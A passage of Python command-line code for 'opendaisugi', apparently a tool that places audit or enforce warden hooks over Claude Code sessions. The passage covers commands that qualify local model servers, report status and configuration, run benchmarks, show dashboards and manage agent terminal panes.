        False, "--dry-run", help="Show the steps and their state; change nothing."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Get a checked session over this directory and watch it. One command, four steps.

    1. find the harness (Claude Code)  2. install the warden hook, scoped to this
    directory only — never a machine-global hook (audit by default)
    3. register a starter envelope keyed to this directory  4. start the
    resident warden, then open the multi-session view. Run it again any time:
    it skips what is already done.
    """
    from opendaisugi import console
    from opendaisugi.start import StartOptions, plan_start, run_start

    if ask and not enforce:
        _fail(
            "the --ask flag only matters in --enforce mode.",
            "in audit mode nothing is ever denied, so there is nothing to ask about.",
            "pass --enforce --ask together, or drop --ask.",
            code=2,
        )

    opts = StartOptions(cwd=Path.cwd(), data_dir=data_dir, enforce=enforce, ask=ask, no_ui=no_ui)
    from opendaisugi.install import WardenRootError

    try:
        steps = plan_start(opts) if dry_run else run_start(opts)
    except WardenRootError as exc:
        typer.echo(f"daisugi start: {exc}. Nothing was changed.", err=True)
        raise typer.Exit(code=2)
    width = max(len(s.key) for s in steps)
    for s in steps:
        console.say(f"  {s.key:<{width}}  {s.state:<7}  {s.text}")
    if any(s.state == "failed" for s in steps):
        raise typer.Exit(code=1)
    if not dry_run:
        from opendaisugi.fence_notice import unconfined_notice

        unconfined_line = unconfined_notice(data_dir / "warden")
        if unconfined_line:
            console.note(unconfined_line)
    if dry_run or no_ui:
        return
    view = next(s for s in steps if s.key == "view")
    if "--tui" in view.text:
        from opendaisugi.tui import run_tui

        console.note("opening the multi-session view…")
        run_tui(data_dir)
    else:
        from opendaisugi.dashboard import run_live

        console.note("opening the live view…")
        run_live(data_dir)


@tiers_app.command("setup")
def setup_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    endpoint: str = typer.Option(
        None,
        "--endpoint",
        help="OpenAI-compatible local /v1 URL to qualify (e.g. http://localhost:8080/v1).",
    ),
    remote: str = typer.Option(
        None,
        "--remote",
        help="host[:port] of a self-hosted model server to probe and record, on Tailscale "
        "or the LAN. Example: --remote gpu-box:11434.",
    ),
    kind: str = typer.Option(
        "auto",
        "--kind",
        help="auto | ollama | openai | anthropic. The wire the host speaks. "
        "With --remote, auto probes in order and stops at the first that answers. "
        "With --endpoint, auto asks the server once whether it is Ollama; ollama and "
        "openai skip the question. An Ollama host gets reasoning_effort none, so a "
        "thinking model answers without thinking.",
    ),
    context: int = typer.Option(
        None,
        "--context",
        help="Override the probed context window in tokens. Example: --context 32768.",
    ),
    model: str = typer.Option(None, "--model", help="Model name served by --endpoint or --remote."),
    threshold: float = typer.Option(
        0.8, "--threshold", help="Min valid-envelope pass rate to promote."
    ),
    repeats: int = typer.Option(1, "--repeats", help="Sample each probe task N times."),
    wire: bool = typer.Option(False, "--wire", help="Persist the model as Tier-1 if it qualifies."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
    matcher: str = typer.Option(
        None,
        "--matcher",
        help="Set the pathway matcher and stop: lexical (the default, no model), potion "
        "(a one-time download of about 30 MB), all-MiniLM-L6-v2 (needs torch) or int8.",
    ),
) -> None:
    """Detect hardware, recommend a local model, and optionally qualify and wire it.

    With no --endpoint or --remote: prints the hardware profile, a size-appropriate
    llamafile recommendation, and the commands to get a local server running. With
    --endpoint and --model: runs the qualification check against the live model and,
    with --wire, persists it as Tier-1 only if it clears the pass-rate threshold.
    With --remote: probes a self-hosted model server and records it as the
    operator's model host. That has nothing to do with local hardware sizing, so
    it skips straight to the probe.
    """
    from opendaisugi.hardware import detect_hardware, recommend_model
    from opendaisugi.local_setup import qualify_local_model, write_tier1_config

    if matcher is not None:
        _set_matcher(data_dir / "config.yaml", matcher)
        return

    if endpoint and remote:
        _fail(
            "--endpoint and --remote are mutually exclusive.",
            "--endpoint qualifies a local /v1 server against the envelope-generation "
            "warden. --remote probes and records a model host for your harness to point at.",
            "run one at a time: --endpoint URL --model NAME, or --remote HOST[:PORT].",
            code=1,
        )

    if remote:
        from opendaisugi.exceptions import ModelHostUnknownError
        from opendaisugi.model_host import describe_host, parse_remote, probe, record

        try:
            host, port = parse_remote(remote)
            info = probe(host, port, kind=kind)
        except ImportError as exc:
            _fail(
                str(exc),
                "the remote probe needs an HTTP client.",
                "run: uv add 'opendaisugi[router]'",
                code=1,
            )
        except ValueError as exc:
            _fail(
                str(exc),
                "--remote takes a bare HOST[:PORT], and --kind takes one of the listed wires.",
                "run: daisugi tiers setup --remote HOST[:PORT] --kind auto",
                code=1,
            )
        try:
            cfg = record(
                info,
                model=model,
                context_window=context,
                config_path=data_dir / "config.yaml",
            )
        except ModelHostUnknownError as exc:
            _fail(
                str(exc),
                "nothing was written. A recorded guess would poison the config.",
                "check that the host is reachable and serves Ollama, an OpenAI-compatible "
                "/v1, or an Anthropic-compatible /v1/messages. Or pass --kind explicitly.",
                code=3 if not info.reachable else 1,
            )
        for line in describe_host(info, cfg):
            typer.echo(line)
        return

    if endpoint and not model:
        typer.echo(
            "--model is required with --endpoint (the model name the local server serves).",
            err=True,
        )
        raise typer.Exit(code=2)

    if endpoint and kind not in ("auto", "ollama", "openai"):
        typer.echo(
            f"--kind {kind!r} does not apply to --endpoint: an endpoint speaks the OpenAI "
            "wire. Use --kind auto, ollama or openai.",
            err=True,
        )
        raise typer.Exit(code=2)

    profile = detect_hardware()
    rec = recommend_model(profile)

    qual = None
    wired = False
    host_kind = None
    served_context = None
    if endpoint:
        from opendaisugi.llm import configured_backend_name
        from opendaisugi.local_setup import DEFAULT_PROBE_TASKS, QUALIFY_TIMEOUT_S
        from opendaisugi.model_host import endpoint_context, endpoint_kind
        from opendaisugi.tier1 import OLLAMA_NO_THINK_EFFORT, HTTPTier1Provider

        # An endpoint is an HTTP server. The claude-code backend ignores it, so
        # it must never be chosen here, by auto-detection or by force.
        if (configured_backend_name() or "").strip() == "claude-code":
            typer.echo(
                "--endpoint cannot be used with the claude-code backend: it would never call "
                "the endpoint. Unset OPENDAISUGI_LLM_BACKEND (or llm_backend in config.yaml), "
                "or set it to api.",
                err=True,
            )
            raise typer.Exit(code=2)
        host_kind = endpoint_kind(endpoint) if kind == "auto" else kind
        provider = HTTPTier1Provider(
            model=model,
            base_url=endpoint,
            backend="api",
            timeout_s=QUALIFY_TIMEOUT_S,
            reasoning_effort=OLLAMA_NO_THINK_EFFORT if host_kind == "ollama" else None,
        )
        from opendaisugi import console

        total = len(DEFAULT_PROBE_TASKS) * max(1, repeats)
        console.note(
            f"qualifying {model} at {endpoint}: {total} probes, up to {QUALIFY_TIMEOUT_S:.0f} s each"
        )
        if host_kind == "ollama":
            console.note(
                "  host: ollama, thinking off (reasoning_effort none); "
                "pass --kind openai to send the request as is"
            )

        def _probe_note(done: int, of: int, outcome: str, reason: str) -> None:
            tail = "" if outcome == "valid" else f": {reason}"
            console.note(f"  probe {done}/{of}: {outcome}{tail}")

        qual = asyncio.run(
            qualify_local_model(
                provider, threshold=threshold, repeats=repeats, progress=_probe_note
            )
        )
        served_context = endpoint_context(endpoint, model)
        if qual.passed and wire:
            write_tier1_config(data_dir, model=model, base_url=endpoint, host_kind=host_kind)
            wired = True

    runtime = "ollama" if host_kind == "ollama" else rec.runtime

    if json_output:
        payload = {
            "hardware": {
                "system": profile.system,
                "arch": profile.arch,
                "cpu_count": profile.cpu_count,
                "ram_gb": profile.ram_gb,
                "vram_gb": profile.vram_gb,
                "gpu_name": profile.gpu_name,
                "unified_memory": profile.unified_memory,
                "model_budget_gb": profile.model_budget_gb,
            },
            "recommendation": {
                "size_class": rec.size_class,
                "params_b_max": rec.params_b_max,
                "quant": rec.quant,
                "runtime": runtime,
                "est_download_gb": rec.est_download_gb,
                "candidate_families": rec.candidate_families,
                "provisional": rec.provisional,
                "rationale": rec.rationale,
            },
            "qualification": None,
        }
        if qual is not None:
            qualification: dict = {
                "attempts": qual.attempts,
                "valid": qual.valid,
                "pass_rate": qual.pass_rate,
                "passed": qual.passed,
                "threshold": qual.threshold,
                "wired": wired,
                "host_kind": host_kind,
                "outcomes": [
                    {"task": task, "outcome": kind, "reason": why}
                    for (task, kind), why in zip(qual.outcomes, qual.reasons, strict=False)
                ],
            }
            if served_context is not None:
                qualification["context_window"] = served_context
            payload["qualification"] = qualification
        typer.echo(json.dumps(payload, indent=2))
        return

    typer.echo(
        f"Hardware: {profile.system}/{profile.arch}, {profile.cpu_count} CPU"
        + (f", {profile.ram_gb}GB RAM" if profile.ram_gb else ", RAM undetected")
        + (
            f", {profile.vram_gb}GB VRAM ({profile.gpu_name})"
            if profile.has_discrete_gpu
            else ", no discrete GPU"
        )
    )
    typer.echo(f"Model budget: ~{profile.model_budget_gb}GB")
    typer.echo("")
    typer.echo(
        f"Recommended: a {rec.size_class}-class instruct model at {rec.quant} "
        f"via {runtime} (~{rec.est_download_gb}GB)."
    )
    typer.echo(
        f"  candidate families (your pick, none verified-best): {', '.join(rec.candidate_families)}"
    )
    typer.echo(f"  {rec.rationale}")
    typer.echo("")
    if qual is None:
        typer.echo("Get a local server running, then qualify + wire it:")
        typer.echo(
            "  1. Pick a model:  daisugi models list   (or any: daisugi models search QUERY)"
        )
        typer.echo("     Fetch its GGUF pinned to a commit:  daisugi models pin <gguf-repo> --pull")
        typer.echo(
            "  2. Serve it with llamafile 0.10.0 or later (github.com/mozilla-ai/llamafile):"
        )
        typer.echo(
            "     llamafile --server -m <model>.gguf --host 127.0.0.1 --port 8080 --nobrowser"
        )
        typer.echo("     or llama.cpp 1.x (v1.0.0 or later, below 2.0):")
        typer.echo("     llama-server -m <model>.gguf --host 127.0.0.1 --port 8080")
        typer.echo(
            "  3. Qualify:   daisugi tiers setup --endpoint http://localhost:8080/v1 --model <name> --wire"
        )
        typer.echo("")
        typer.echo(
            "Pathway matcher: lexical by default (no model, no download). For better recall:"
        )
        typer.echo("  daisugi tiers setup --matcher potion   (a one-time download of about 30 MB)")
    else:
        verdict = "PASSED" if qual.passed else "FAILED"
        typer.echo(
            f"Qualification: {verdict} — {qual.valid}/{qual.attempts} valid envelopes "
            f"(pass rate {qual.pass_rate:.0%}, threshold {qual.threshold:.0%})."
        )
        if served_context is not None:
            typer.echo(f"  Context window: {served_context} tokens (what the server serves).")
        if host_kind is not None:
            typer.echo(
                f"  Host kind: {host_kind}"
                + (" (thinking off: reasoning_effort none)" if host_kind == "ollama" else "")
            )
        failure = None if qual.passed else qual.first_failure()
        if failure is not None:
            typer.echo(f"  → First failure ({failure[0]}): {failure[1]}")
        if wired:
            typer.echo(
                f"  → Wired as Tier-1 in {data_dir}; `daisugi onboard`/`tend` will now defer to it."
            )
        elif qual.passed and not wire:
            typer.echo("  → Passed. Re-run with --wire to persist it as Tier-1.")
        else:
            errored = sum(1 for _, kind in qual.outcomes if kind == "error")
            if errored == qual.attempts:
                typer.echo(
                    "  → ALL attempts errored — this is a wiring problem, not model capacity. "
                    "Check the server is reachable at --endpoint and serving /v1, and that "
                    "--model matches the name it serves."
                )
            elif qual.all_failures_truncated():
                typer.echo(
                    "  → Every failed probe was truncated: the model stops at the token limit "
                    "before the envelope is complete. Turn thinking off at the server, or "
                    "raise its output limit, then re-run."
                )
            else:
                typer.echo(
                    "  → Not promoted. Try a larger model, a higher quant, or lower --threshold deliberately."
                )


_MATCHERS = ("lexical", "potion", "all-MiniLM-L6-v2", "int8")


def _set_matcher(path: Path, matcher: str) -> None:
    """`tiers setup --matcher`: record the pathway matcher in config.yaml."""
    from opendaisugi.config import load_config, save_config

    if matcher not in _MATCHERS:
        _fail(
            f"{matcher!r} is not a pathway matcher.",
            "the built matchers are " + ", ".join(_MATCHERS) + ".",
            "run: daisugi tiers setup --matcher potion",
            code=2,
        )
    cfg = load_config(path)
    was = cfg.matcher_model
    save_config(cfg.model_copy(update={"matcher_model": matcher}), path)
    typer.echo(f"Pathway matcher set to {matcher} (was {was}) in {path}.")
    if matcher != was:
        typer.echo(
            "A new matcher embeds text differently. Run `daisugi tend` to re-embed pathways."
        )


@app.command("setup", hidden=True)
def setup_moved_cmd() -> None:
    """Moved: `daisugi setup` is now `daisugi tiers setup` (same flags).

    A stub, not a redirect: `setup` and `tiers` aren't similar enough for
    Click's own "Did you mean" to bridge them, and the global rule here is
    that a removed command still points at its replacement.
    """
    _fail(
        "`daisugi setup` moved.",
        "hardware detection and local-model qualification now live under `tiers`.",
        "run: daisugi tiers setup",
        code=2,
    )


@app.command("status", rich_help_panel="Start here")
def status_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    threshold: float | None = typer.Option(
        None,
        "--threshold",
        help="Pathway retrieval threshold to display; default: the active backend's.",
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show day-one readiness: are token savings live and are actions verified?"""
    from opendaisugi.onboarding import gather_status

    rep = gather_status(data_dir, threshold=threshold)
    from opendaisugi.fence_notice import unconfined_notice

    unconfined_line = unconfined_notice(Path(rep.data_dir) / "warden")
    open_files = bool(unconfined_line)

    if json_output:
        payload = dict(rep.__dict__)
        payload["data_dir"] = str(rep.data_dir)
        payload["token_savings_ready"] = rep.token_savings_ready
        payload["trust_ready"] = rep.trust_ready
        payload["shell_decomposition_ready"] = rep.shell_decomposition_ready
        if open_files:
            payload["unconfined"] = True
        typer.echo(json.dumps(payload, indent=2))
        return

    ok = "✓"
    no = "✗"
    typer.echo(f"opendaisugi status (data dir: {rep.data_dir})")
    typer.echo("")
    typer.echo("Token savings (pathway routing):")
    if rep.search_extra_installed:
        typer.echo(f"  {ok} [search] extra installed")
    else:
        from opendaisugi._search import selected_matcher

        typer.echo(
            f"  {no} matcher {selected_matcher()} is not a built embedder — pathways disabled; "
            "set matcher_model: lexical or potion"
        )
    typer.echo(f"  • compiled pathways: {rep.pathway_count} ({rep.pathway_hits} hits)")
    typer.echo(f"  • retrieval threshold: {rep.retrieval_threshold:.2f}")
    typer.echo(
        f"  → {ok + ' token savings are LIVE' if rep.token_savings_ready else no + ' not yet — run `daisugi onboard`'}"
    )
    typer.echo("")
    typer.echo("Trust (verified actions):")
    typer.echo(
        f"  • journal traces: {rep.journal_total} "
        f"({rep.journal_passed} verified, {rep.journal_failed} rejected)"
    )
    typer.echo("  • verification: strict at stakes high/physical (rejects unprovable invariants)")
    if open_files:
        typer.echo(f"  • {unconfined_line}")
    typer.echo(
        f"  • dialect would-denies: {rep.word_would_deny_plans} plans in the journal, "
        f"{rep.word_would_deny_calls} calls in the warden's audit log"
    )
    if not rep.shell_decomposition_enabled:
        typer.echo("  • compound shell (`a && b`): rejected outright (ADR-0010 opt-in is off)")
    elif rep.shell_decomposition_ready:
        typer.echo("  • compound shell (`a && b`): decomposed, every head allowlist-checked")
    else:
        typer.echo(
            f"  {no} compound shell: the opt-in is ON but the bash grammar is MISSING, "
            "so every compound command is denied — install it with: "
            "uv add 'opendaisugi[shell]'"
        )
    typer.echo(
        f"  → {ok + ' journal populated; replay any action with `daisugi journal replay <id>`' if rep.trust_ready else no + ' empty — run `daisugi onboard` or start capturing'}"
    )
    typer.echo("")
    typer.echo("Local model (Tier-1 — cheap envelope generation):")
    from opendaisugi.hardware import detect_hardware, recommend_model
    from opendaisugi.local_setup import load_configured_tier1

    configured = load_configured_tier1(data_dir)
    if configured is not None:
        typer.echo(
            f"  {ok} wired: {getattr(configured, 'model', '?')} @ {getattr(configured, 'base_url', 'default')}"
        )
        typer.echo("  → onboard/tend defer bulk envelope generation to your local model")
    else:
        prof = detect_hardware()
        rec = recommend_model(prof)
        typer.echo(
            f"  {no} none wired — hardware budget ~{prof.model_budget_gb:.0f}GB "
            f"→ recommends a {rec.size_class}-class model"
        )
        typer.echo("  → run `daisugi tiers setup` to pick, qualify, and wire a local model")


@app.command("config", rich_help_panel="Settings")
def config_cmd(
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show every setting as daisugi will use it, and where each one came from.

    Sources: file (config.yaml in the data directory), default, env, auto (detected),
    hook (an installed Claude Code warden hook's --mode). After plan 5's `daisugi
    start`, the winning hook may be a per-directory one, not the machine-global
    one `daisugi install` writes — this reports BOTH the machine-global
    hook (~/.claude/settings.json) and the current directory's
    (./.claude/settings.json) when either or both exist, and the effective
    `warden_mode (resolved)` is whichever is stricter (both fire; an enforce
    anywhere denies), never just one of them read in isolation.
    """
    from opendaisugi.config import resolved_config, unknown_config_keys

    path = data_home() / "config.yaml"
    fields = resolved_config(path)
    unknown = unknown_config_keys(path)
    if json_output:
        body = {f.key: {"value": f.value, "source": f.source} for f in fields}
        body["_meta"] = {"path": str(path), "unknown_keys_ignored": unknown}
        typer.echo(json.dumps(body, indent=2))
        return
    width = max(len(f.key) for f in fields)
    typer.echo(f"config file: {path}{'' if path.exists() else '  (not present)'}")
    for f in fields:
        typer.echo(f"  {f.key:<{width}}  {f.value}  ({f.source})")
    if unknown:
        typer.echo(f"  unknown keys ignored: {', '.join(unknown)}")


@app.command("bench", hidden=True)
def bench_cmd(
    layer: str = typer.Argument(..., help="A layer name, or 'pairs', or 'all'."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    corpus: Path = typer.Option(None, "--corpus", help="Read this corpus instead of the default."),
    live: bool = typer.Option(False, "--live", help="Run the real option, not the recorded one."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Compare the options within one layer over a small committed corpus.

    Every table names the corpus it read and the command that reproduces it. An
    option that is not installed prints as absent with its install command.
    """
    from opendaisugi.bench.corpus import CorpusMissing
    from opendaisugi.bench.registry import BenchOpts, BenchRefused, layer_names, run_bench
    from opendaisugi.bench.table import render, to_dict, to_json

    names = layer_names()
    targets = names if layer == "all" else [layer]
    if layer != "all" and layer not in names:
        typer.echo(f"No bench for {layer!r}.", err=True)
        typer.echo(f"Layers: {', '.join(names)}, all.", err=True)
        typer.echo("Run `daisugi bench verifier` to see one.", err=True)
        raise typer.Exit(code=1)
    tables = []
    for name in targets:
        try:
            if name == "pairs":
                from opendaisugi.bench.pairs import index_of, run_all

                pair_tables = run_all(BenchOpts(corpus=corpus, live=live, data_dir=data_dir))
                # `bench pairs` shows the five. `bench all` shows only the
                # index, so a full sweep stays one screen.
                tables.extend(pair_tables if layer == "pairs" else [index_of(pair_tables)])
            else:
                tables.append(
                    run_bench(name, BenchOpts(corpus=corpus, live=live, data_dir=data_dir))
                )
        except (CorpusMissing, BenchRefused) as exc:
            typer.echo(str(exc), err=True)
            raise typer.Exit(code=1) from exc
    if json_output:
        if layer in ("all", "pairs"):
            typer.echo(json.dumps([to_dict(t) for t in tables], indent=2))
        else:
            typer.echo(to_json(tables[0]))
        return
    for i, table in enumerate(tables):
        if i:
            typer.echo("")
        typer.echo(render(table))


@app.command("modules", hidden=True)
def modules_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
    pieces: bool = typer.Option(
        False, "--pieces", help="Show the six pieces: on or off here, and the command for each."
    ),
) -> None:
    """Show the module wiring: what's active, available to swap in, or an open slot."""
    from opendaisugi.modules import pieces_json, render_pieces, render_wiring, wiring_json
    from opendaisugi.voice.models import parakeet_usable

    if pieces:
        typer.echo(pieces_json(data_dir) if json_output else render_pieces(data_dir))
        return

    ok = parakeet_usable()
    typer.echo(
        wiring_json(data_dir, parakeet_ok=ok)
        if json_output
        else render_wiring(data_dir, parakeet_ok=ok)
    )


@app.command("dashboard", rich_help_panel="Start here")
def dashboard_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    once: bool = typer.Option(False, "--once", help="Render one frame and exit (no live loop)."),
    json_output: bool = typer.Option(
        False, "--json", help="Emit live wiring as JSON (superset of `modules --json`)."
    ),
    interval: float = typer.Option(2.0, "--interval", help="Seconds between live refreshes."),
    tui: bool = typer.Option(
        False, "--tui", help="Interactive Textual GUI with click-to-swap (needs the tui extra)."
    ),
    serve: bool = typer.Option(
        False, "--serve", help="Serve the GUI to a browser via local textual-serve (tui extra)."
    ),
    host: str = typer.Option("127.0.0.1", "--host", help="Bind host for --serve."),
    port: int = typer.Option(8000, "--port", help="Bind port for --serve."),
) -> None:
    """The live 'factory floor': the module map with real throughput gauges.

    Three surfaces over one data layer. The default is a pure-stdlib live frame
    that refreshes in place on a terminal (--once for a single frame, --json for
    a machine-readable superset of `daisugi modules --json`). --tui opens the
    interactive Textual GUI with click-to-swap; --serve streams that same GUI to
    a browser locally (no external relay). Both --tui/--serve need the [tui]
    extra. Every surface reads the same stores read-only.
    """
    from opendaisugi.dashboard import dashboard_json, render_dashboard, run_live

    if json_output:
        typer.echo(dashboard_json(data_dir))
        return
    if once:
        typer.echo(render_dashboard(data_dir))
        return
    if serve or tui:
        from opendaisugi.tui import TextualNotInstalled

        try:
            if serve:
                from opendaisugi.tui import serve as serve_gui

                typer.echo(f"serving the dashboard GUI at http://{host}:{port} (Ctrl-C to stop)")
                serve_gui(data_dir, host=host, port=port, interval=interval)
            else:
                from opendaisugi.tui import run_tui

                run_tui(data_dir, interval=interval)
        except TextualNotInstalled as e:
            typer.echo(str(e), err=True)
            raise typer.Exit(code=1) from e
        except KeyboardInterrupt:
            typer.echo("")
        return
    try:
        run_live(data_dir, interval=interval)
    except KeyboardInterrupt:
        typer.echo("")  # leave the cursor on a fresh line after Ctrl-C


_BACKEND_OPT = typer.Option(None, "--backend", help="Force a backend: coppice, herdr, or tmux.")
_FLOOR_DATA_DIR_OPT = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory.")
_SOCKET_OPT = typer.Option(None, "--socket", help="Coppice socket path for this call only.")
_READ_SOURCES = ("visible", "recent", "detection")
_VALID_UNTIL = ("idle", "working", "blocked", "done", "any")
_VALID_KINDS = ("pty", "headless")


def _floor_config(data_dir: Path, socket: Path | None = None):
    """The config the floor reads.

    A loaded Config carries its own data_dir field, independent of the path it was
    read from, so it is pinned here to what --data-dir named: every backend built
    from this config agrees with the CLI on where daisugi's data lives. socket,
    when given, overrides floor.coppice_socket for this call only, on a copy of
    the config; the loaded config itself is never mutated.
    """
    from opendaisugi.config import load_config

    config = load_config(data_dir / "config.yaml").model_copy(update={"data_dir": data_dir})
    if socket is not None:
        config = config.model_copy(
            update={"floor": config.floor.model_copy(update={"coppice_socket": str(socket)})}
        )
    return config


def _floor_backend(name: str | None, data_dir: Path, socket: Path | None = None):
    """Pick the backend or exit 3 with the command that installs one.

    Naming coppice is asking for coppice, so an explicit --backend coppice may start
    the server once. auto never does, and neither does backends.
    """
    from opendaisugi.exceptions import FloorNotAvailable
    from opendaisugi.floor.registry import pick_backend

    try:
        return pick_backend(_floor_config(data_dir, socket), name=name, autostart=name == "coppice")
    except FloorNotAvailable as exc:
        typer.echo(str(exc), err=True)
        raise typer.Exit(code=3) from exc


def _pane_ref(backend, pane: str):
    from opendaisugi.floor import PaneRef

    return PaneRef(backend.name, pane)


def _call_backend(fn, *args, **kwargs):
    """Call a backend method, turning its failure into a clean exit.

    An OpenDaisugiError already has its own handling in main() and passes through
    untouched, at exit 1. A CoppiceError is checked first, ahead of that generic
    pass-through: one whose code is internal and whose message says the server
    closed the connection, or that its reply was not JSON, is the backend
    dying mid-call, and one whose code is server_closed is the server
    answering that it is already shutting down. All three are a dropped
    connection, an unreachable host, not a user error, so all three exit 3
    the same way a dropped socket does. Every other CoppiceError
    (bad_request, no_such_pane, and the rest) is a request the server
    understood and refused, so it stays at 1. A ValueError or RuntimeError
    means the backend refused the request: exit 1. Any OSError, including
    FileNotFoundError, ConnectionError, and TimeoutError, means the backend is
    unreachable: exit 3. No caller of this function ever sees a raw traceback
    from tmux or herdr again.
    """
    from opendaisugi.exceptions import OpenDaisugiError
    from opendaisugi.floor.coppice_backend import CoppiceError

    try:
        return fn(*args, **kwargs)
    except CoppiceError as exc:
        dropped_connection = exc.code == "internal" and (
            "closed the connection" in str(exc) or "is not JSON" in str(exc)
        )
        if dropped_connection or exc.code == "server_closed":
            _fail(
                str(exc),
                "The backend is unreachable.",
                "Check the backend with `daisugi coppice backends`.",
                code=3,
            )
        raise
    except OpenDaisugiError:
        raise
    except (ValueError, RuntimeError) as exc:
        _fail(
            str(exc),
            "The backend refused the request.",
            "Check the pane id with `daisugi coppice list`.",
        )
    except OSError as exc:
        _fail(
            str(exc),
            "The backend is unreachable.",
            "Check the backend with `daisugi coppice backends`.",
            code=3,
        )


@coppice_app.command("backends")
def coppice_backends_cmd(
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Which pane backends this box has, and what to run for the ones it does not.

    Always exits 0. Nothing installed is an answer, not a failure.
    """
    from opendaisugi.floor.registry import backend_statuses

    rows = backend_statuses(_floor_config(data_dir, socket))
    if json_output:
        typer.echo(json.dumps([asdict(r) for r in rows], indent=2))
        return
    typer.echo(f"{'backend':<10}{'available':<12}why")
    for row in rows:
        why = "" if row.available else f"{row.why_not}. {row.fix}"
        typer.echo(f"{row.name:<10}{'yes' if row.available else 'no':<12}{why}")


@coppice_app.command("spawn")
def coppice_spawn_cmd(
    argv: list[str] = typer.Argument(
        None, help="The command to run, after --. Omit it to run --harness from the coppice config."
    ),
    cwd: Path = typer.Option(
        None, "--cwd", help="Working directory for the pane. Not needed with --task."
    ),
    label: str = typer.Option("", "--label", help="A short name for the pane."),
    kind: str = typer.Option("pty", "--kind", help="pty or headless."),
    harness: str = typer.Option(None, "--harness", help="Adapter name for a headless pane."),
    task: str = typer.Option(None, "--task", help="Task id the pane works for. coppice only."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Start a command in a new pane and print its id.

    With no command after --, --harness names a [harness.<name>] table in
    the coppice config, and its command and args run. With --task the pane
    works for that task and runs in its worktree, so --cwd may be left out.
    """
    if cwd is None and task is None:
        _fail(
            "spawn needs --cwd DIR or --task ID.",
            "A pane runs somewhere: name the directory, or the task whose worktree it is.",
            "Try: daisugi coppice spawn --cwd . -- claude",
        )
    # The hints name the place the caller gave: the directory, or the task.
    where = f"--task {task}" if cwd is None else f"--cwd {cwd}"
    if kind not in _VALID_KINDS:
        _fail(
            f"no pane kind {kind!r}.",
            f"The floor spawns one of: {', '.join(_VALID_KINDS)}.",
            f"Try: daisugi coppice spawn --kind headless {where} -- claude",
        )
    cmd = list(argv or [])
    if not cmd:
        from opendaisugi.floor.registry import coppice_config_path, harness_command

        if not harness:
            _fail(
                "spawn needs a command or --harness NAME.",
                "Put the command after --.",
                f"Try: daisugi coppice spawn {where} -- claude",
            )
        found = harness_command(harness)
        if found is None:
            _fail(
                f"no harness named {harness!r} in {coppice_config_path()}.",
                f"Run coppice once to write it, or add [harness.{harness}] "
                f'with command = "{harness}".',
                f"Try: daisugi coppice spawn {where} -- {harness}",
            )
        cmd = found
    chosen = _floor_backend(backend, data_dir, socket)
    # harness is in the master spec's protocol, so every backend takes it. tmux and
    # herdr ignore it. No except-TypeError retry: that would swallow a real TypeError
    # raised inside spawn and silently run it again.
    ref = _call_backend(
        chosen.spawn,
        cwd=cwd,
        cmd=cmd,
        env={},
        label=label or (argv[0] if argv else harness),
        kind=kind,
        harness=harness or None,
        task=task or None,
    )
    if json_output:
        typer.echo(json.dumps({"pane": ref.id, "backend": chosen.name}))
        return
    typer.echo(f"{ref.id}  backend {chosen.name}")


@coppice_app.command("list")
def coppice_list_cmd(
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Every pane, its label, its state, and where that state came from."""
    chosen = _floor_backend(backend, data_dir, socket)
    panes = _call_backend(chosen.list)
    rows = [
        {
            "pane": info.ref.id,
            "label": info.label,
            "cwd": info.cwd,
            "kind": info.kind,
            "state": info.state.state if info.state else "unknown",
            "source": info.state.source if info.state else "none",
        }
        for info in panes
    ]
    if json_output:
        typer.echo(json.dumps(rows, indent=2))
        return
    if not rows:
        typer.echo("no panes. Start one with `daisugi coppice spawn --cwd . -- claude`.")
        return
    typer.echo(f"{'pane':<12}{'label':<18}{'state':<10}{'source':<10}cwd")
    for row in rows:
        typer.echo(
            f"{row['pane']:<12}{row['label'][:17]:<18}{row['state']:<10}"
            f"{row['source']:<10}{row['cwd']}"
        )


@coppice_app.command("prompt")
def coppice_prompt_cmd(
    pane: str = typer.Argument(..., help="Pane id."),
    text: str = typer.Argument(..., help="The prompt."),
    wait: bool = typer.Option(False, "--wait", help="Block until the agent answers."),
    timeout: float = typer.Option(60.0, "--timeout", help="Seconds to wait."),
    backend: str = _BACKEND_OPT,
    data_dir: Path = _FLOOR_DATA_DIR_OPT,
    socket: Path = _SOCKET_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Send a prompt. A headless pane gets an agent prompt. A pty pane gets typed text."""
    from opendaisugi.floor.registry import prompt_pane

    chosen = _floor_backend(backend, data_dir, socket)
    how = _call_backend(
        prompt_pane, chosen, _pane_ref(chosen, pane), text, wait=wait, timeout_s=timeout
    )
    if json_output:
        typer.echo(json.dumps({"pane": pane, "how": how}))
        return
    typer.echo(f"{how} to {pane}")


@coppice_app.command("wait")
def coppice_wait_cmd(
    pane: str = typer.Argument(..., help="Pane id."),
    until: str = typer.Option("idle", "--until", help="idle, working, blocked, done, or any."),
